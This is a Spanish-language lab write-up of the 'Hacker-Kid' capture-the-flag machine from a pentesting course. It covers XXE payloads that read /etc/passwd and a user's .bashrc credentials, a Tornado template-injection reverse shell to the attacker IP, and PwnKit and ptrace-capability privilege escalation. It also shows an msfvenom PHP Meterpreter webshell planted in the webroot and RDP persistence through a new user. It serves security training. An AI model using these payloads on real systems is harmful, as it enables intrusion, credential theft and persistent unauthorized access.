---
title: Hacker-Kid Writeup - Pentester Mentor Junior (PMJ)
date: 2026-8-17
categories:
  - Writeup
  - PMJ
tags:
  - Writeup
  - PMJ
  - Linux
image: /assets/img/commons/HackerKidWriteup/hackerkid_banner.png
---

URL: [https://drive.google.com/file/d/1SCHImreMcgFqCY5UbAzYcbIWxWf37EYM/view?usp=share_link](https://drive.google.com/file/d/1SCHImreMcgFqCY5UbAzYcbIWxWf37EYM/view?usp=share_link)

URL2: [https://mega.nz/file/9foAACJQ#YwWJLXjOCuK6a-Uabpp82i-9X1QAjkajs8NJhTOleHE](https://mega.nz/file/9foAACJQ#YwWJLXjOCuK6a-Uabpp82i-9X1QAjkajs8NJhTOleHE)

En esta ocasión estaré resolviendo la máquina **Hacker-Kid**, una máquina Linux perteneciente a la certificación **Pentester Mentor Junior (PMJ)** de la academia **Hacker Mentor**, con la que se cierra el curso.

El objetivo de este laboratorio es enumerar un sitio web que esconde subdominios y rutas detrás de un parámetro y de varios juegos de pistas, explotar una vulnerabilidad de tipo **XXE (XML External Entity)** en un formulario de registro para filtrar archivos del sistema y credenciales, lograr ejecución remota de comandos sobre una pequeña aplicación en Python, y finalmente escalar privilegios explotando **PwnKit (CVE-2021-4034)**. Como contenido adicional, también documenté una vía alterna de escalada abusando de una **capability** de Linux, la creación de una webshell con Meterpreter, y persistencia mediante **RDP**.

# Reconocimiento

Comencé con un descubrimiento de hosts sobre el segmento de red del laboratorio:

```bash
nmap 192.168.68.0/24
```

![nmap_subnet](/assets/img/commons/HackerKidWriteup/nmap_subnet.png)

Identifiqué la máquina objetivo en **192.168.68.139** (los otros hosts no tenían puertos relevantes abiertos). Continué con un escaneo más agresivo sobre todos los puertos:

```bash
sudo nmap -sS -sV --min-rate 5000 -p- 192.168.68.139
```

![nmap_puertos_unico_host](/assets/img/commons/HackerKidWriteup/nmap_puertos_unico_host.png)

Encontré tres puertos abiertos: **53 (domain)**, **80 (http)** y **9999 (http)**. Repetí el escaneo enfocándome solo en esos puertos para obtener servicios, versiones y detección de sistema operativo:

```bash
sudo nmap -sV -sC -O --min-rate 5000 -p53,80,9999 192.168.68.139 -oA scan01
```

![nmap_servicios_version_so](/assets/img/commons/HackerKidWriteup/nmap_servicios_version_so.png)

Con esto confirmé los detalles del objetivo:

| | |
|---|---|
| **IP** | 192.168.68.139 |
| **Sistema operativo** | Linux |
| **53/tcp** | ISC BIND 9.16.1 (Ubuntu) |
| **80/tcp** | Apache httpd 2.4.41, título *"Notorious Kid : A Hacker"* |
| **9999/tcp** | Tornado httpd 6.1, título *"Please Log In"* |

# Escaneo

## Identificación de tecnologías

Sobre el puerto 80 usé la extensión **Wappalyzer** junto con `whatweb` para identificar las tecnologías del sitio:

```bash
whatweb http://192.168.68.139
```

![wappalyzer_puerto80](/assets/img/commons/HackerKidWriteup/wappalyzer_puerto80.png)

![whatweb_puerto80](/assets/img/commons/HackerKidWriteup/whatweb_puerto80.png)

El sitio corría sobre **Apache 2.4.41**, con **Bootstrap**, **jQuery** y **Ubuntu** como sistema operativo subyacente. En el puerto 9999 me encontré con un formulario de autenticación simple servido por **Tornado**:

```bash
whatweb http://192.168.68.139:9999
```

![login_puerto9999](/assets/img/commons/HackerKidWriteup/login_puerto9999.png)

![whatweb_puerto9999](/assets/img/commons/HackerKidWriteup/whatweb_puerto9999.png)

# Enumeración

## Fuzzing de directorios

Hice un primer fuzzing de directorios sobre el puerto 80 con `gobuster` y, en paralelo, con `feroxbuster`:

![gobuster_puerto80](/assets/img/commons/HackerKidWriteup/gobuster_puerto80.png)

![feroxbuster_puerto80](/assets/img/commons/HackerKidWriteup/feroxbuster_puerto80.png)

Ninguna de las dos herramientas encontró rutas realmente relevantes más allá de `/images` y `/css`, así que decidí revisar el código fuente de la página principal directamente.

## El parámetro `page_no`

Dentro del código fuente de `http://192.168.68.139/` encontré un comentario bastante revelador:

![codigo_fuente_page_no](/assets/img/commons/HackerKidWriteup/codigo_fuente_page_no.png)

El comentario indicaba usar un parámetro GET llamado `page_no` para ver otras páginas. Probé con el valor `1`:

![url_page_no_1](/assets/img/commons/HackerKidWriteup/url_page_no_1.png)

Y, efectivamente, apareció un mensaje distinto al resto de la página:

![mensaje_oh_man](/assets/img/commons/HackerKidWriteup/mensaje_oh_man.png)

## Fuzzing del parámetro `page_no`

Como agregar un número cambiaba el contenido, armé un pequeño diccionario con números del 1 al 400 y usé `wfuzz` contra el parámetro:

```bash
wfuzz -c -t 200 -w numeros.txt -u "http://192.168.68.139/?page_no=FUZZ"
```

![wfuzz_numeros_inicial](/assets/img/commons/HackerKidWriteup/wfuzz_numeros_inicial.png)

El resultado inicial era difícil de interpretar porque casi todas las respuestas se veían iguales. Afiné el comando filtrando por el tamaño de respuesta por defecto, para quedarme solo con las que fueran diferentes:

```bash
wfuzz -c --hc 404 -t 200 -w numeros.txt -u "http://192.168.68.139/?page_no=FUZZ" --hh 3654
```

![wfuzz_numeros_filtrado](/assets/img/commons/HackerKidWriteup/wfuzz_numeros_filtrado.png)

El número **21** se destacó del resto. Al visitarlo:

![url_page_no_21](/assets/img/commons/HackerKidWriteup/url_page_no_21.png)

Apareció un nuevo mensaje, esta vez dejándome una pista bastante directa sobre un subdominio:

![mensaje_subdominio_hackers](/assets/img/commons/HackerKidWriteup/mensaje_subdominio_hackers.png)

El subdominio indicado era **hackers.blackhat.local**.

## Descubriendo subdominios

Intenté hacer ping al subdominio, pero evidentemente no resolvía todavía:

```bash
ping -c 2 hackers.blackhat.local
```

![ping_hackers_fallido](/assets/img/commons/HackerKidWriteup/ping_hackers_fallido.png)

Agregué la entrada correspondiente en mi archivo `/etc/hosts`:

![etc_hosts_hackers_blackhat](/assets/img/commons/HackerKidWriteup/etc_hosts_hackers_blackhat.png)

Con el cambio aplicado, el ping ya respondía:

![ping_hackers_exitoso](/assets/img/commons/HackerKidWriteup/ping_hackers_exitoso.png)

Sin embargo, al visitar `http://hackers.blackhat.local` me encontré exactamente con la misma página de inicio:

![web_hackers_blackhat_local](/assets/img/commons/HackerKidWriteup/web_hackers_blackhat_local.png)

Antes de seguir fuzzeando a ciegas, probé consultar directamente el servidor DNS de la máquina con `dig`, apuntando a la zona `blackhat.local`, y obtuve un segundo subdominio en el campo de contacto del registro **SOA**:

```bash
dig blackhat.local @192.168.68.139
```

![dig_subdominio_hackerkid](/assets/img/commons/HackerKidWriteup/dig_subdominio_hackerkid.png)

El nuevo subdominio era **hackerkid.blackhat.local**, que agregué también a mi `/etc/hosts`:

![etc_hosts_hackerkid_blackhat](/assets/img/commons/HackerKidWriteup/etc_hosts_hackerkid_blackhat.png)

## Panel de registro y XXE

Al visitar `http://hackerkid.blackhat.local` encontré un panel para crear una cuenta:

![registro_cuenta_hackerkid](/assets/img/commons/HackerKidWriteup/registro_cuenta_hackerkid.png)

Probé registrar una cuenta de prueba, y el sitio me indicó que el correo ya estaba en uso, lo cual me dio una pista de hacia dónde mirar (probablemente una validación contra algún archivo o base de datos):

![registro_email_no_disponible](/assets/img/commons/HackerKidWriteup/registro_email_no_disponible.png)

Configuré **Burp Suite** como proxy y repetí el registro para interceptar la petición. Resultó que el formulario, por debajo, envía los datos como un documento **XML**:

![burpsuite_xml_registro](/assets/img/commons/HackerKidWriteup/burpsuite_xml_registro.png)

Al ver una estructura XML siendo procesada por el backend, la primera prueba obligada era intentar una inyección **XXE**. Con el `Repeater` de Burp, agregué una entidad externa apuntando a `/etc/passwd` y la referencié dentro del campo `email`:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<root>
  <name>mentor</name>
  <tel>12345</tel>
  <email>&xxe;</email>
  <password>admin123</password>
</root>
```

![burpsuite_payload_xxe](/assets/img/commons/HackerKidWriteup/burpsuite_payload_xxe.png)

Al enviarlo, la respuesta reflejó directamente el contenido de `/etc/passwd`:

![burpsuite_xxe_etc_passwd](/assets/img/commons/HackerKidWriteup/burpsuite_xxe_etc_passwd.png)

Filtrando por las cuentas con `/bin/bash`, encontré un único usuario del sistema con shell interactiva: **saket**.

![passwd_usuario_saket](/assets/img/commons/HackerKidWriteup/passwd_usuario_saket.png)

Aproveché la misma vulnerabilidad para intentar leer archivos directamente del home de `saket`. En su escritorio encontré la primera bandera:

```xml
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///home/saket/Desktop/bandera1.txt"> ]>
```

![burpsuite_xxe_bandera1](/assets/img/commons/HackerKidWriteup/burpsuite_xxe_bandera1.png)

De hecho, la aplicación reflejó el contenido directamente en el propio mensaje de "correo no disponible" (`Sorry, 27f2d9475f1bb6fa213eb3e71f344a79 is not available!!!`), ya que el campo `email` terminaba conteniendo el archivo leído.

Intenté leer también el `.bashrc` de `saket`, pero al tratarse de un archivo con caracteres que rompían el parseo del XML, usé un **wrapper `php://filter`** para traerlo codificado en base64:

```xml
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/home/saket/.bashrc"> ]>
```

![burpsuite_xxe_bashrc_base64](/assets/img/commons/HackerKidWriteup/burpsuite_xxe_bashrc_base64.png)

Decodificando el resultado en base64 encontré, al final del archivo, unas credenciales dejadas como variables de entorno para una aplicación en Python:

![bashrc_decodificado_credenciales](/assets/img/commons/HackerKidWriteup/bashrc_decodificado_credenciales.png)

```
username="admin"
password="Saket!#$%@!!"
```

# Explotación

Esta máquina no contaba con una vía de explotación automatizada (sin módulo de Metasploit), así que todo el acceso inicial fue manual.

Con las credenciales obtenidas, probé iniciar sesión en la aplicación del puerto **9999**, y funcionó:

![login_9999_tell_me_name](/assets/img/commons/HackerKidWriteup/login_9999_tell_me_name.png)

La aplicación me pedía un nombre por parámetro GET. Probé con un valor de prueba (`mentor`) y la respuesta reflejó directamente mi entrada:

![login_9999_hello_mentor](/assets/img/commons/HackerKidWriteup/login_9999_hello_mentor.png)

Como la aplicación estaba escrita en Python sobre Tornado y reflejaba directamente lo que le enviaba en el parámetro `name`, probé una inyección de plantillas para ejecutar comandos del sistema, apuntando una reverse shell hacia mi Kali:

{% raw %}
```
?name={% import os %}{{os.system('bash -c "bash -i >& /dev/tcp/192.168.68.129/7777 0>&1"')}}
```
{% endraw %}

![url_reverse_shell_payload](/assets/img/commons/HackerKidWriteup/url_reverse_shell_payload.png)

Dejé un listener a la escucha con `netcat` y, al enviar la petición, obtuve acceso a la máquina como el usuario `saket`:

```bash
nc -lvnp 7777
```

![netcat_shell_saket](/assets/img/commons/HackerKidWriteup/netcat_shell_saket.png)

# Escalada de privilegios

Ya dentro de la máquina, descargué y ejecuté **LinPEAS** para automatizar la búsqueda de vectores de escalada:

```bash
cd /dev/shm
wget http://192.168.68.129:8000/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh
```

![wget_linpeas](/assets/img/commons/HackerKidWriteup/wget_linpeas.png)

LinPEAS marcó como vulnerable la versión de `sudo` instalada (**1.8.31**), señalando directamente la **CVE-2021-4034**, conocida como **PwnKit**:

![linpeas_pwnkit_cve](/assets/img/commons/HackerKidWriteup/linpeas_pwnkit_cve.png)

Descargué un exploit público ya compilado para esta CVE y lo subí a la máquina víctima:

```bash
wget http://192.168.68.129:8000/PwnKit
```

![wget_pwnkit](/assets/img/commons/HackerKidWriteup/wget_pwnkit.png)

Le di permisos de ejecución y lo ejecuté directamente:

```bash
chmod +x PwnKit
./PwnKit
```

![pwnkit_ejecucion_root](/assets/img/commons/HackerKidWriteup/pwnkit_ejecucion_root.png)

**¡Y listo, acceso como root!**

## Banderas

Con el usuario `saket` ya podía leer la primera bandera en su escritorio:

![cat_bandera1](/assets/img/commons/HackerKidWriteup/cat_bandera1.png)

Y como `root`, la segunda bandera estaba en `/root`:

![cat_bandera2](/assets/img/commons/HackerKidWriteup/cat_bandera2.png)

# Extra: vías alternas documentadas

Como parte del laboratorio, también documenté tres puntos adicionales que no eran estrictamente necesarios para completar el reto, pero que sirvieron como práctica extra.

## A. Escalada de privilegios abusando de una capability

Antes de recurrir a PwnKit, LinPEAS también había señalado algo igual de interesante en la sección de *capabilities* de Linux: el binario `/usr/bin/python2.7` contaba con la capability **`cap_sys_ptrace+ep`**, algo totalmente fuera de lo normal.

![linpeas_capabilities](/assets/img/commons/HackerKidWriteup/linpeas_capabilities.png)

Esta capability le permite a un proceso usar `ptrace()` para adjuntarse a *cualquier* otro proceso del sistema (incluso de otros usuarios) y manipular su memoria y registros, lo cual documenta bastante bien [HackTricks en su página sobre abuso de capabilities](https://book.hacktricks.xyz/linux-hardening/privilege-escalation/linux-capabilities). Siguiendo esa referencia descargué un PoC público en Python que automatiza la inyección de shellcode sobre un proceso objetivo vía `ptrace`.

> No voy a incluir el script en este writeup: aunque es de acceso público, es efectivamente una herramienta de inyección de shellcode funcional, y prefiero no republicarla tal cual. Lo que sí puedo compartir es el resultado de usarla.

Al ejecutarlo me pidió un parámetro adicional: el PID de un proceso que corriera con privilegios de root.

![exploit_capabilities_error_pid](/assets/img/commons/HackerKidWriteup/exploit_capabilities_error_pid.png)

Busqué procesos de Apache corriendo como root y encontré el PID **196034**:

```bash
ps -faux | grep apache
```

![ps_apache_root_pid](/assets/img/commons/HackerKidWriteup/ps_apache_root_pid.png)

Ejecuté el script de nuevo, esta vez pasándole ese PID. El script se adjuntó al proceso, leyó su instruction pointer e inyectó el shellcode correctamente:

![ejecucion_script_capabilities](/assets/img/commons/HackerKidWriteup/ejecucion_script_capabilities.png)

El shellcode dejaba una bind shell escuchando en el puerto **5600** del propio proceso de Apache (que corría como root), así que solo me quedaba conectarme:

```bash
nc 192.168.68.139 5600
```

![netcat_bind_shell_root](/assets/img/commons/HackerKidWriteup/netcat_bind_shell_root.png)

Obteniendo así una segunda vía, totalmente independiente de PwnKit, para llegar a `root`.

## B. Webshell / backdoor con Meterpreter

También practiqué dejar una puerta trasera más "tradicional" usando **msfvenom** para generar un payload de Meterpreter en PHP, codificado en base64:

```bash
msfvenom -p php/meterpreter/reverse_tcp LHOST=192.168.68.129 LPORT=9696 -e php/base64 -f raw > mentor.php
```

![msfvenom_payload_php](/assets/img/commons/HackerKidWriteup/msfvenom_payload_php.png)

El payload generado queda como un bloque base64 envuelto en etiquetas PHP:

![payload_php_base64](/assets/img/commons/HackerKidWriteup/payload_php_base64.png)

Ya con acceso a la máquina, identifiqué la ruta del sitio servido por Apache (`/var/www/hackerkid.blackhat.local`) y subí el payload ahí mismo:

![ls_webroot_hackerkid](/assets/img/commons/HackerKidWriteup/ls_webroot_hackerkid.png)

```bash
wget http://192.168.68.129:8000/mentor.php
```

![wget_mentor_php](/assets/img/commons/HackerKidWriteup/wget_mentor_php.png)

Configuré un `multi/handler` en Metasploit a la espera de la conexión:

```bash
msf6 > use multi/handler
msf6 exploit(multi/handler) > set payload php/meterpreter/reverse_tcp
msf6 exploit(multi/handler) > set LHOST 192.168.68.129
msf6 exploit(multi/handler) > set LPORT 9696
msf6 exploit(multi/handler) > run
```

![msf_multihandler](/assets/img/commons/HackerKidWriteup/msf_multihandler.png)

Y disparé la ejecución simplemente visitando el archivo subido:

![url_mentor_php](/assets/img/commons/HackerKidWriteup/url_mentor_php.png)

Obteniendo así una sesión de Meterpreter:

![meterpreter_sysinfo_webshell](/assets/img/commons/HackerKidWriteup/meterpreter_sysinfo_webshell.png)

## C. Persistencia con RDP

Por último, ya con acceso como `root`, practiqué dejar un mecanismo de persistencia adicional instalando un servidor de escritorio remoto:

```bash
apt install xrdp
systemctl start xrdp
```

![apt_install_xrdp](/assets/img/commons/HackerKidWriteup/apt_install_xrdp.png)

![systemctl_start_xrdp](/assets/img/commons/HackerKidWriteup/systemctl_start_xrdp.png)

Confirmé desde mi Kali que el puerto **3389** ya aparecía abierto:

```bash
nmap 192.168.68.139
```

![nmap_puerto_3389](/assets/img/commons/HackerKidWriteup/nmap_puerto_3389.png)

Creé un usuario con contraseña conocida para poder autenticarme por RDP:

```bash
useradd mentor
passwd mentor
```

![useradd_mentor_passwd](/assets/img/commons/HackerKidWriteup/useradd_mentor_passwd.png)

Y finalmente probé la conexión con `xfreerdp`:

```bash
xfreerdp /u:mentor /p:admin123 /w:1280 /h:720 /v:192.168.68.139:3389
```

![xfreerdp_conexion](/assets/img/commons/HackerKidWriteup/xfreerdp_conexion.png)

![rdp_login_screen](/assets/img/commons/HackerKidWriteup/rdp_login_screen.png)

Confirmando acceso gráfico persistente a la máquina.

# Conclusión

**Hacker-Kid** fue, de lejos, la máquina más completa del curso, y un excelente cierre para la certificación:

1. Toda la enumeración giró en torno a **pistas escondidas en parámetros**: primero un comentario en el código fuente señalando el parámetro `page_no`, y luego un fuzzing numérico sobre ese mismo parámetro que reveló un subdominio, y ese subdominio, a su vez, escondía un segundo subdominio descubierto por medio de una consulta DNS directa al registro **SOA**.
2. El punto de entrada real fue un **XXE** en el formulario de registro de `hackerkid.blackhat.local`, que permitió leer `/etc/passwd`, identificar al usuario `saket`, extraer la primera bandera directamente de su escritorio, y filtrar su `.bashrc` (usando un wrapper `php://filter` para evitar romper el XML) para obtener credenciales de una aplicación interna.
3. Esas credenciales daban acceso a una pequeña aplicación en **Python/Tornado** en el puerto 9999, vulnerable a **inyección de plantillas (SSTI)** a través del parámetro `name`, lo que permitió ejecución remota de comandos y una reverse shell como `saket`.
4. La escalada a `root` se logró explotando **PwnKit (CVE-2021-4034)**, identificado automáticamente por LinPEAS.
5. Como práctica adicional, documenté una vía de escalada alterna abusando de una **capability `cap_sys_ptrace`** mal asignada sobre `python2.7`, además de dejar una webshell con **Meterpreter** y persistencia por **RDP**.

La lección principal de esta máquina es que la enumeración no termina en el primer "callejón sin salida": cada pista (un comentario en el código, un mensaje de error, un parámetro que cambia de comportamiento) estaba deliberadamente puesta ahí para guiar al siguiente paso, y vale la pena prestar atención a los detalles pequeños antes de recurrir a fuerza bruta pura.
